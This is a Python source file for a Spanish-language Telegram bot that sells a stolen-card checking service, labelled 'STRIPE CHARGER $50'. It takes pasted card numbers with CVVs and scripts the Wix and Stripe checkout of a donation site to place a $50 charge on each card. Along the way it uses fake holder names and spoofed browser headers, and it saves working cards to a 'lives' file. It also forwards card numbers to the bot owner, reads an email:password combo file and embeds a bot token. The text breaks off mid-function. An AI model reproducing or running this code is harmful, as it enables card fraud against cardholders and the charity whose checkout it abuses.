#!/usr/bin/env python3
from datetime import datetime
import json
import os
import queue
import random
import re
import sys
import threading
import time
import uuid
import requests
from telebot import apihelper, TeleBot
from telebot.types import InlineKeyboardButton, InlineKeyboardMarkup

# Activar reintentos automáticos en fallas de red de Telegram
apihelper.RETRY_ON_ERROR = True

# Detectar ruta (Railway o Local)
if getattr(sys, "frozen", False):
    BASE_DIR = os.path.dirname(sys.executable)
else:
    BASE_DIR = os.path.dirname(__file__)

# =========================================================
# CONFIGURACIÓN DESDE VARIABLES DE ENTORNO (RAILWAY)
# =========================================================
TOKEN = os.getenv("TOKEN", "8531578967:AAEZykF8G26VsWB2C27h-ign6P3X7-Xrx0s")
PROPIETARIO_ID_ENV = os.getenv("PROPIETARIO_ID", "5504611412")
try:
    PROPIETARIO_ID = int(PROPIETARIO_ID_ENV)
except ValueError:
    PROPIETARIO_ID = 5504611412

bot = TeleBot(TOKEN)

# Estado global del bot
estado = {
    "en_progreso": False,
    "detener": False,
    "total": 0,
    "procesados": 0,
    "exitosos": 0,
    "fallidos": 0,
    "lista_exitos": [],
    "lista_fallos": [],
    "usuario_actual": "Anónimo",
    "chat_id_actual": None,
    "user_id_actual": None
}
estado_lock = threading.Lock()
cola_tareas = queue.Queue()
usuarios_espera_alerta = set()
espera_lock = threading.Lock()

# Contadores globales
contador_fail = 0
contador_success = 0
contador_expiradas = 0

# =========================================================
# RUTAS PERSISTENTES (VOLUMEN DE RAILWAY)
# =========================================================
DATA_DIR = os.path.join(BASE_DIR, "data") if os.path.exists(os.path.join(BASE_DIR, "data")) else BASE_DIR
os.makedirs(DATA_DIR, exist_ok=True)

ARCHIVO_CLIENTES = os.path.join(DATA_DIR, "clientes.txt")
LIVES_FILE = os.path.join(DATA_DIR, "lives_stripe_charger_50.txt")
FAIL_FILE = os.path.join(DATA_DIR, "fail_stripe_charger_50.txt")

creditos_lock = threading.Lock()

COSTO_SUCCESS = 5
COSTO_FAIL = 0
CREDITOS_INICIALES = 40  # 🎁 Créditos gratis para nuevos usuarios


def notificar_propietario(mensaje):
    """Envía un mensaje de log/reporte al propietario."""
    try:
        bot.send_message(PROPIETARIO_ID, mensaje, parse_mode="HTML")
    except Exception as e:
        print(f"Error al notificar al propietario: {e}")


def cargar_clientes():
    clientes = {}
    if not os.path.exists(ARCHIVO_CLIENTES):
        return clientes
    with open(ARCHIVO_CLIENTES, "r", encoding="utf-8") as f:
        for linea in f:
            linea = linea.strip()
            if not linea or linea.startswith("#"):
                continue
            partes = [p.strip() for p in linea.split(",")]
            if len(partes) >= 3:
                uid, uname, creds = partes[:3]
                try:
                    clientes[uid] = {"username": uname, "creditos": int(creds)}
                except ValueError:
                    pass
    return clientes


def guardar_clientes(clientes):
    with open(ARCHIVO_CLIENTES, "w", encoding="utf-8") as f:
        for uid, data in clientes.items():
            f.write(f"{uid},{data['username']},{data['creditos']}\n")


def obtener_saldo(user_id):
    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        if user_str in clientes:
            return clientes[user_str]["creditos"]
        return None


def registrar_usuario(user_id, username):
    """Registra al usuario y le otorga 40 créditos gratis si es su primera vez."""
    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        clean_uname = (username or "anonimo").lstrip("@")

        if user_str in clientes:
            if clientes[user_str]["username"] != clean_uname:
                clientes[user_str]["username"] = clean_uname
                guardar_clientes(clientes)
            return False, clientes[user_str]["creditos"]

        clientes[user_str] = {"username": clean_uname, "creditos": CREDITOS_INICIALES}
        guardar_clientes(clientes)

        notificar_propietario(
            f"👤 <b>NUEVO REGISTRO EN EL BOT (+40 CRÉDITOS)</b>\n"
            f"• <b>Usuario:</b> @{clean_uname}\n"
            f"• <b>ID:</b> <code>{user_id}</code>\n"
            f"• <b>Bono otorgado:</b> 40 créditos gratis"
        )
        return True, CREDITOS_INICIALES


def modificar_creditos_por_identificador(identificador, cantidad):
    """Permite sumar o restar créditos buscando por ID o Username."""
    with creditos_lock:
        clientes = cargar_clientes()
        id_buscado = str(identificador).strip().lstrip("@")

        user_key = None
        if id_buscado in clientes:
            user_key = id_buscado
        else:
            for uid, data in clientes.items():
                if data["username"].lower() == id_buscado.lower():
                    user_key = uid
                    break

        if not user_key:
            return False, "Usuario no encontrado en la base de datos."

        clientes[user_key]["creditos"] += cantidad
        if clientes[user_key]["creditos"] < 0:
            clientes[user_key]["creditos"] = 0

        nuevo_saldo = clientes[user_key]["creditos"]
        guardar_clientes(clientes)
        return True, (user_key, clientes[user_key]["username"], nuevo_saldo)


def cobrar_creditos_por_resultado(user_id, es_exito):
    costo = COSTO_SUCCESS if es_exito else COSTO_FAIL
    if costo == 0:
        return obtener_saldo(user_id) or 0, 0

    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        if user_str in clientes:
            clientes[user_str]["creditos"] = max(
                0, clientes[user_str]["creditos"] - costo
            )
            nuevo_saldo = clientes[user_str]["creditos"]
            guardar_clientes(clientes)
            return nuevo_saldo, costo
        return 0, costo


def formatear_mes_gate(mes_str: str) -> str:
    """Deja el mes en un solo dígito (1-9) excepto 10, 11 y 12."""
    mes_limpio = mes_str.strip()
    if mes_limpio.isdigit():
        mes_int = int(mes_limpio)
        if mes_int in (10, 11, 12):
            return str(mes_int)
        return str(mes_int)
    return mes_limpio


def validar_tarjeta(cc, mes, anio, cvv):
    if not (cc.isdigit() and len(cc) in [15, 16]):
        return False, "FORMATO_INVALIDO_CC"
    if not (mes.isdigit() and 1 <= int(mes) <= 12):
        return False, "FORMATO_INVALIDO_MES"
    if len(anio) == 2:
        anio_4 = f"20{anio}"
    elif len(anio) == 4:
        anio_4 = anio
    else:
        return False, "FORMATO_INVALIDO_ANIO"
    if not (cvv.isdigit() and len(cvv) in [3, 4]):
        return False, "FORMATO_INVALIDO_CVV"

    ahora = datetime.now()
    anio_int = int(anio_4)
    mes_int = int(mes)

    if anio_int < ahora.year or (anio_int == ahora.year and mes_int < ahora.month):
        return False, "EXPIRADA"

    return True, anio_4


def notificar_usuarios_en_espera():
    with espera_lock:
        if not usuarios_espera_alerta:
            return
        for u_id in list(usuarios_espera_alerta):
            try:
                bot.send_message(
                    u_id,
                    "🔔 <b>¡El sistema ya está libre!</b> Ya puedes enviar tu nuevo lote de tarjetas.",
                    parse_mode="HTML"
                )
            except Exception:
                pass
        usuarios_espera_alerta.clear()


def obtener_menu_principal():
    markup = InlineKeyboardMarkup()
    btn_check = InlineKeyboardButton("⚡ STRIPE CHARGER $50", callback_data="btn_check_ccs")
    btn_saldo = InlineKeyboardButton("💰 Mis Créditos", callback_data="btn_saldo")
    btn_instrucciones = InlineKeyboardButton("📖 Instrucciones", callback_data="btn_instrucciones")
    btn_formato = InlineKeyboardButton("📌 Formato Correcto", url="https://t.me/filtro_carbon_bot")
    btn_comprar = InlineKeyboardButton("🛒 Comprar", url="https://t.me/Juanper33z")
    btn_grupo = InlineKeyboardButton("📢 Mi Grupo", url="https://t.me/+kIN_CgyaWP5lZDUx")

    markup.row(btn_check, btn_saldo)
    markup.row(btn_instrucciones, btn_formato)
    markup.row(btn_comprar, btn_grupo)
    return markup


def generar_resumen_proceso(user_id=None):
    saldo_actual = obtener_saldo(user_id) if user_id else "N/A"
    resumen = (
        "📊 <b>RESUMEN DEL PROCESO (STRIPE CHARGER $50)</b>\n"
        "─────────────────────────\n"
        f"<b>Total procesadas:</b> {estado['procesados']}/{estado['total']}\n"
        f"✅ <b>SUCCESS:</b> {estado['exitosos']}\n"
        f"❌ <b>FAIL:</b> {estado['fallidos']}\n"
        f"⏳ <b>EXPIRADAS:</b> {contador_expiradas}\n"
        "─────────────────────────\n"
        f"💰 <b>Saldo actual:</b> {saldo_actual} créditos\n"
    )
    return resumen


def generar_informe_propietario():
    saldo_usuario = obtener_saldo(estado["user_id_actual"]) if estado["user_id_actual"] else "N/A"

    informe = f"🏁 <b>REPORTES Y RESULTADOS DE LOTE (STRIPE CHARGER $50)</b>\n"
    informe += f"👤 <b>Usuario:</b> @{estado['usuario_actual']} (<code>{estado['user_id_actual']}</code>)\n"
    informe += f"💰 <b>Saldo restante:</b> {saldo_usuario} cr.\n"
    informe += f"📊 <b>Totales:</b> {estado['procesados']}/{estado['total']} (✅ {estado['exitosos']} | ❌ {estado['fallidos']})\n\n"

    informe += "🟢 <b>ÉXITOS (LIVES):</b>\n"
    if estado["lista_exitos"]:
        for item in estado["lista_exitos"]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
    else:
        informe += "<i>Ninguna tarjeta aprobada.</i>\n"

    informe += "\n🔴 <b>FALLOS (FAILS):</b>\n"
    if estado["lista_fallos"]:
        for item in estado["lista_fallos"][:25]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
        if len(estado["lista_fallos"]) > 25:
            informe += f"<i>...y {len(estado['lista_fallos']) - 25} fallos más.</i>\n"
    else:
        informe += "<i>Sin fallos registrados.</i>\n"

    return informe


def solicitar_datos_ccs(chat_id, user_id):
    saldo = obtener_saldo(user_id)
    if saldo is None:
        bot.send_message(chat_id, "❌ No estás registrado. Escribe /start primero.")
        return

    if saldo < COSTO_SUCCESS:
        bot.send_message(
            chat_id,
            f"⛔ <b>Saldo insuficiente para iniciar:</b> Tienes <b>{saldo} créditos</b> y necesitas al menos <b>{COSTO_SUCCESS} créditos</b> para procesar.",
            parse_mode="HTML",
        )
        return

    with estado_lock:
        if estado["en_progreso"]:
            markup_aviso = InlineKeyboardMarkup()
            markup_aviso.add(InlineKeyboardButton("🔔 Avisarme cuando esté libre", callback_data="btn_avisar"))
            bot.send_message(
                chat_id,
                "⚠️ Ya hay un proceso de verificación en ejecución. ¿Deseas que te avise en cuanto quede desocupado?",
                reply_markup=markup_aviso,
            )
            return

    msg = bot.send_message(
        chat_id,
        f"📋 <b>Gate STRIPE CHARGER $50 Active</b>\n"
        f"💳 <b>Saldo disponible: {saldo} créditos</b>\n"
        f"<i>(Costo: {COSTO_SUCCESS} créditos por SUCCESS | Fails totalmente GRATIS)</i>\n\n"
        "Envía tus tarjetas o sube un archivo <code>.txt</code> en formato:\n"
        "<code>CC|MM|AAAA|CVV</code>\n"
        "<i>(El mes de 1 dígito se enviará sin cero a la izquierda; 10, 11 y 12 se mantienen en 2 dígitos)</i>",
        parse_mode="HTML",
    )
    bot.register_next_step_handler(msg, recibir_datos_lote)


def extraer_valor_lr(texto: str, izq: str, der: str) -> str:
    idx_izq = texto.find(izq)
    if idx_izq == -1:
        return ""
    inicio = idx_izq + len(izq)
    idx_der = texto.find(der, inicio)
    if idx_der == -1:
        return ""
    return texto[inicio:idx_der]


def procesar_tarjeta_api(correo, password, linea_cc):
    try:
        cc_partes = linea_cc.split("|")
        cc = cc_partes[0].strip()
        mm = formatear_mes_gate(cc_partes[1])
        yyyy = cc_partes[2].strip()
        ccv = cc_partes[3].strip()
        linea_envio = f"{cc}|{mm}|{yyyy}|{ccv}"
    except IndexError:
        return False, "Formato incorrecto en la línea de tarjeta"

    session = requests.Session()
    headers_base_157 = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "es-419,es;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Priority": "u=1, i",
    }
    headers_chrome_80 = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
        "Pragma": "no-cache",
        "Accept": "*/*",
    }

    try:
        # 1. get_token
        resp_tok = session.get(
            "https://www.ecopil.org/_api/v1/access-tokens",
            headers=headers_chrome_80,
            timeout=15
        )
        source_tok = resp_tok.text
        tokencart = extraer_valor_lr(source_tok, '"intId":-666,"accessToken":"', '"},"')
        tokee4444 = extraer_valor_lr(source_tok, '"intId":27,"accessToken":"', '"},"')
        if not tokee4444:
            return False, "No se pudo obtener TOKEE4444"

        # 2. GET_TOKEN_FINAL (calculate cart)
        calc_payload = json.dumps({"cartId": "8b68ca0b-0467-4859-9d7a-4911045c239c"})
        calc_headers = {
            **headers_base_157,
            "Host": "www.ecopil.org",
            "Content-Length": str(len(calc_payload)),
            "X-Wix-Consistent": "sQrSaQAAAaIegHVb.7cb3358e:5",
            "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.CalculateCart,entity=wix.ecom.v2.cart",
            "Authorization": tokee4444,
            "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
            "Content-Type": "application/json",
            "Origin": "https://www.ecopil.org",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
        }
        resp_calc = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts/8b68ca0b-0467-4859-9d7a-4911045c239c/calculate",
            headers=calc_headers,
            data=calc_payload,
            timeout=15
        )
        try:
            calc_json = resp_calc.json()
            price_verification_token = calc_json.get("priceVerificationToken", "")
        except Exception:
            price_verification_token = ""

        # 3. GEN_TOKEN_CC
        gen_payload = json.dumps({
            "cvv": ccv,
            "creditCard": {
                "number": cc,
                "expiration": {
                    "month": int(mm),
                    "year": int(yyyy)
                },
                "additionalInformation": {
                    "holderName": "juan perez lopez"
                },
                "billingAddress": {}
            }
        })
        gen_headers = {
            **headers_base_157,
            "Host": "cashier-pci.wixapps.net",
            "Content-Length": str(len(gen_payload)),
            "X-Wix-Brand": "wix",
            "Authorization": tokee4444,
            "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
            "Content-Type": "application/json",
            "Origin": "https://cashier-pci.wixapps.net",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://cashier-pci.wixapps.net/card-form?locale=es&providerId=com.stripe&parentOrigin=https%3A%2F%2Fwww.ecopil.org&msid=390faaee-dafd-48eb-a4bc-38baeef05eb0&visitorId=f185bf8d-ff34-4f1b-b0ef-5e035180e55f&siteOwnerId=0a044b16-e087-4261-a5d3-460a61680769",
            "Connection": "keep-alive",
        }
        resp_gen = session.post(
            "https://cashier-pci.wixapps.net/_api/payment-gateway-web/tokenize/v2/tokens",
            headers=gen_headers,
            data=gen_payload,
            timeout=15
        )
        source_gen = resp_gen.text

        if (
            '{"message":"Unexpected Payments exception","details":{}}' in source_gen
            or '{"message":"Could not parse JSON","details":{}}' in source_gen
        ):
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | CUSTOM: Payments exception / parse error\n")
            return False, "CUSTOM: Payments exception / parse error"

        if '{"token":{"token":"' not in source_gen:
            msg_err = source_gen.strip()[:120] or "Error al tokenizar tarjeta"
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {msg_err}\n")
            return False, msg_err

        token_cc = extraer_valor_lr(source_gen, '{"token":{"token":"', '","')
        if not token_cc:
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | Token CC vacío\n")
            return False, "Token CC vacío"

        # 4. get_visitor_id
        idd2 = str(uuid.uuid4())
        resp_vis = session.get(
            f"https://www.ecopil.org/_api/v1/access-tokens?cacheBust={idd2}",
            headers=headers_chrome_80,
            timeout=15
        )
        try:
            visitor_id2 = resp_vis.json().get("visitorId", "")
        except Exception:
            visitor_id2 = ""

        # 5. GET_NAME
        first_name = "Juan"
        last_name = "Perez"
        try:
            resp_name = session.get(
                "https://randomuser.me/api/?nat=es",
                headers=headers_chrome_80,
                timeout=10
            )
            results_name = resp_name.json().get("results", [])
            if results_name:
                nombre_obj = results_name[0].get("name", {})
                first_name = nombre_obj.get("first", first_name)
                last_name = nombre_obj.get("last", last_name)
        except Exception:
            pass

        holder_name = f"{first_name} {last_name}".lower()

        # 6. TOKEN_V2 (payment-details)
        pay_details_payload = json.dumps({
            "details": {
                "paymentMethod": "creditCard",
                "billingAddress": {},
                "redirectTarget": "EMBEDDED",
                "installments": 1,
                "card": {
                    "numberToken": token_cc,
                    "securityCodeToken": token_cc,
                    "holderName": holder_name,
                    "expiryMonth": int(mm),
                    "expiryYear": int(yyyy)
                },
                "buyerInfo": {
                    "buyerId": visitor_id2,
                    "buyerLanguage": "es"
                },
                "clientInfo": {
                    "deviceFingerprint": "1fffc3f1c05eca4eb6255ae6ff1d3873"
                }
            }
        })
        pay_details_headers = {
            **headers_base_157,
            "Host": "www.ecopil.org",
            "Content-Length": str(len(pay_details_payload)),
            "X-Wix-Brand": "wix",
            "Authorization": tokee4444,
            "X-Xsrf-Token": "1795808007|b3EcUGuubvvB",
            "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
            "Content-Type": "application/json",
            "Origin": "https://www.ecopil.org",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.ecopil.org/checkout?checkoutId=8b68ca0b-0467-4859-9d7a-4911045c239c&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true",
        }
        resp_details = session.post(
            "https://www.ecopil.org/_api/payment-services-web/payments/v2/payment-details",
            headers=pay_details_headers,
            data=pay_details_payload,
            timeout=15
        )
        try:
            details_id = resp_details.json().get("detailsId", "")
        except Exception:
            details_id = ""

        # 7. CARRO_TOKEN ($50 ONE_TIME)
        cart_payload = json.dumps({
            "cart": {
                "settings": {
                    "lockGiftCard": True,
                    "lockCouponCode": True
                },
                "source": {
                    "channelType": "OTHER_PLATFORM"
                }
            },
            "catalogItems": [
                {
                    "catalogReference": {
                        "appId": "333b456e-dd48-4d6b-b32b-9fd48d74e163",
                        "catalogItemId": "2c882aa1-c6c2-4e62-b524-c300209c357f",
                        "options": {
                            "amount": 50,
                            "frequency": "ONE_TIME"
                        }
                    },
                    "quantity": 1
                }
            ]
        })
        cart_headers = {
            **headers_base_157,
            "Host": "www.ecopil.org",
            "Content-Length": str(len(cart_payload)),
            "X-Wix-Brand": "wix",
            "Authorization": tokencart or tokee4444,
            "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%224d432572-9526-4dab-b1e7-b4f017dd0b50%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%7D",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
            "X-Wix-Linguist": "es|es-mx|true|390faaee-dafd-48eb-a4bc-38baeef05eb0",
            "Content-Type": "application/json",
            "Origin": "https://www.ecopil.org",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.395ab825.bundle.min.js",
        }
        resp_cart = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts",
            headers=cart_headers,
            data=cart_payload,
            timeout=15
        )
        carro_tok = extraer_valor_lr(resp_cart.text, '{"id":"', '","createdDate"')

        # 8. TESTEAR_CC (place-order)
        place_payload = json.dumps({
            "cartId": carro_tok,
            "priceVerificationToken": price_verification_token,
            "paymentToken": details_id,
            "redirectUrls": {
                "errorUrl": f"https://www.eorg/checkout?checkoutId={carro_tok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=error",
                "cancelUrl": f"https://www.ecopil.org/checkout?checkoutId={carro_tok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=cancel",
                "successUrl": "https://www.ecopil.org/donation-thank-you-page/?orderid={orderId}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f",
                "pendingUrl": "https://www.ecopil.org/donation-thank-you-page/?orderid={orderId}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f"
            },
            "savePaymentMethod": False,
            "delayCapture": False
        })
        place_headers = {
            **headers_base_157,
            "Host": "www.ecopil.org",
            "Content-Length": str(len(place_payload)),
            "X-Time-Budget": "30000",
            "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.PlaceOrder,entity=wix.ecom.v2.cart",
            "Authorization": tokee4444,
            "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
            "Content-Type": "application/json",
            "Origin": "https://www.ecopil.org",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
        }
        resp_place = session.post(
            f"https://www.ecopil.org/_api/cart-v2/v2/carts/{carro_tok}/place-order",
            headers=place_headers,
            data=place_payload,
            timeout=20
        )
        source_place = resp_place.text

        description = ""
        completed = ""
        try:
            place_json = resp_place.json()
            description = str(place_json.get("description", ""))
            completed = str(place_json.get("completed", ""))
        except Exception:
            pass

        detalle_str = f"completed={completed} | {description}".strip(" |") or source_place.strip()[:120]

        if (
            '"completed":true}' in source_place.replace(" ", "").lower()
            or '"completed":true' in source_place.lower()
            or "paymentResponseToken" in source_place
        ):
            with open(LIVES_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {detalle_str}\n")
            return True, detalle_str

        if 'description":"Invalid payment status: DECLINED"' in source_place or "DECLINED" in source_place.upper():
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {detalle_str}\n")
            return False, detalle_str

        with open(FAIL_FILE, "a", encoding="utf-8") as f:
            f.write(f"{linea_envio} | {detalle_str}\n")
        return False, detalle_str

    except Exception as e:
        err_msg = f"Error en STRIPE CHARGER $50: {e}"
        with open(FAIL_FILE, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {err_msg}\n")
        return False, err_msg


def worker_principal():
    while True:
        if estado["detener"]:
            time.sleep(0.5)
            continue

        if cola_tareas.empty():
            time.sleep(1)
            continue

        tarea = cola_tareas.get()
        try:
            chat_id = tarea.get("chat_id")
            user_id = tarea.get("user_id")
            linea_cc = tarea.get("linea_cc")
            correo = tarea.get("correo")
            password = tarea.get("password")

            if user_id:
                saldo_actual = obtener_saldo(user_id)
                if saldo_actual is None or saldo_actual < COSTO_SUCCESS:
                    with estado_lock:
                        estado["en_progreso"] = False
                    bot.send_message(
                        chat_id,
                        f"⛔ <b>Proceso detenido:</b> Tu saldo actual es de <b>{saldo_actual} créditos</b> y necesitas al menos <b>{COSTO_SUCCESS} créditos</b> para continuar procesando.",
                        parse_mode="HTML"
                    )
                    break

            exito, mensaje_resultado = procesar_tarjeta_api(correo, password, linea_cc)

            if user_id:
                cobrar_creditos_por_resultado(user_id, exito)

            with estado_lock:
                estado["procesados"] += 1
                if exito:
                    estado["exitosos"] += 1
                    estado["lista_exitos"].append({"cc": linea_cc, "msg": mensaje_resultado})
                else:
                    estado["fallidos"] += 1
                    estado["lista_fallos"].append({"cc": linea_cc, "msg": mensaje_resultado})

            notificar_resultado_telegram(chat_id, exito, linea_cc, mensaje_resultado)

            with estado_lock:
                if estado["procesados"] >= estado["total"] or estado["detener"]:
                    estado["en_progreso"] = False
                    if estado["procesados"] >= estado["total"]:
                        resumen_final = generar_resumen_proceso(user_id)
                        bot.send_message(
                            chat_id,
                            "🏁 <b>¡Proceso completado con éxito!</b>\n\n" + resumen_final,
                            parse_mode="HTML"
                        )
                        notificar_propietario(generar_informe_propietario())
                        notificar_usuarios_en_espera()

        except Exception as e:
            print(f"Error en worker HTTP: {e}")
        finally:
            cola_tareas.task_done()

        time.sleep(1)


def notificar_resultado_telegram(chat_id, exito, linea_cc, mensaje_detectado):
    if not chat_id:
        return
    status_texto = "SUCCESS✅" if exito else "FAIL❌"
    mensaje = f"STATUS: {status_texto}\n💳 <code>{linea_cc}</code>\n💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>"
    try:
        bot.send_message(chat_id, mensaje, parse_mode="HTML")
    except Exception:
        pass


def recibir_datos_lote(message):
    chat_id = message.chat.id
    user_id = message.from_user.id
    username = message.from_user.username or "Anonimo"
    texto_entrada = ""

    if message.document:
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded_file = bot.download_file(file_info.file_path)
            texto_entrada = downloaded_file.decode("utf-8", errors="ignore")
        except Exception as e:
            bot.send_message(chat_id, f"❌ Error al leer el archivo: {e}")
            return
    elif message.text:
        texto_entrada = message.text

    if not texto_entrada.strip():
        bot.send_message(chat_id, "⚠️ No se recibió texto válido.")
        return

    patron = re.compile(r'(\d{15,16})\s*\|\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})')

    tarjetas_validas = []
    tarjetas_rechazadas = []

    for linea in texto_entrada.splitlines():
        linea = linea.strip()
        if not linea:
            continue
        coincidencia = patron.search(linea)
        if not coincidencia:
            tarjetas_rechazadas.append((linea, "FORMATO_MAL"))
            continue

        cc, mes, anio, cvv = coincidencia.groups()
        es_valida, resultado = validar_tarjeta(cc, mes, anio, cvv)

        if es_valida:
            mes_gate = formatear_mes_gate(mes)
            linea_limpia = f"{cc}|{mes_gate}|{resultado}|{cvv}"
            tarjetas_validas.append(linea_limpia)
        else:
            tarjetas_rechazadas.append((linea, resultado))

    if tarjetas_rechazadas:
        reporte_descartes = "⚠️ <b>Tarjetas omitidas (Sin cobro de créditos):</b>\n\n"
        for item, motivo in tarjetas_rechazadas[:20]:
            reporte_descartes += f"❌ <code>{item}</code> ➔ <b>{motivo}</b>\n"
        bot.send_message(chat_id, reporte_descartes, parse_mode="HTML")

    if not tarjetas_validas:
        bot.send_message(
            chat_id,
            "⛔ Ninguna tarjeta válida para procesar.\n\n"
            "💡 Si tienes un texto sin formato, usa @filtro_carbon_bot para ordenarlos.",
            parse_mode="HTML"
        )
        return

    combos_path = os.path.join(BASE_DIR, "COMBO.txt")
    if not os.path.exists(combos_path):
        bot.send_message(chat_id, "❌ No se encontró el archivo `combo.txt` en el servidor.")
        return

    with open(combos_path, "r", encoding="utf-8") as f:
        combos = [l.strip() for l in f if ":" in l and l.strip()]

    if not combos:
        bot.send_message(chat_id, "❌ El archivo `combo.txt` está vacío.")
        return

    while not cola_tareas.empty():
        try:
            cola_tareas.get_nowait()
            cola_tareas.task_done()
        except queue.Empty:
            break

    with estado_lock:
        estado["en_progreso"] = True
        estado["detener"] = False
        estado["total"] = len(tarjetas_validas)
        estado["procesados"] = 0
        estado["exitosos"] = 0
        estado["fallidos"] = 0
        estado["lista_exitos"] = []
        estado["lista_fallos"] = []
        estado["usuario_actual"] = username
        estado["chat_id_actual"] = chat_id
        estado["user_id_actual"] = user_id

    global contador_expiradas
    contador_expiradas += len([r for r in tarjetas_rechazadas if r[1] == "EXPIRADA"])

    for linea_cc in tarjetas_validas:
        linea_combo = random.choice(combos)
        try:
            correo, password = linea_combo.split(":", 1)
        except ValueError:
            continue

        cola_tareas.put({
            "linea_cc": linea_cc,
            "correo": correo.strip(),
            "password": password.strip(),
            "chat_id": chat_id,
            "user_id": user_id
        })

    bot.send_message(
        chat_id,
        f"🚀 <b>Lote aceptado:</b> {len(tarjetas_validas)} tarjetas en cola (STRIPE CHARGER $50).",
        parse_mode="HTML"
    )

    notificar_propietario(
        f"🚀 <b>NUEVO CHEQUEO INICIADO (STRIPE CHARGER $50)</b>\n"
        f"• <b>Usuario:</b> @{username} (<code>{user_id}</code>)\n"
        f"• <b>Total de CCs:</b> {len(tarjetas_validas)}"
    )


@bot.message_handler(commands=["start"])
def cmd_start(message):
    uid = message.from_user.id
    uname = message.from_user.username
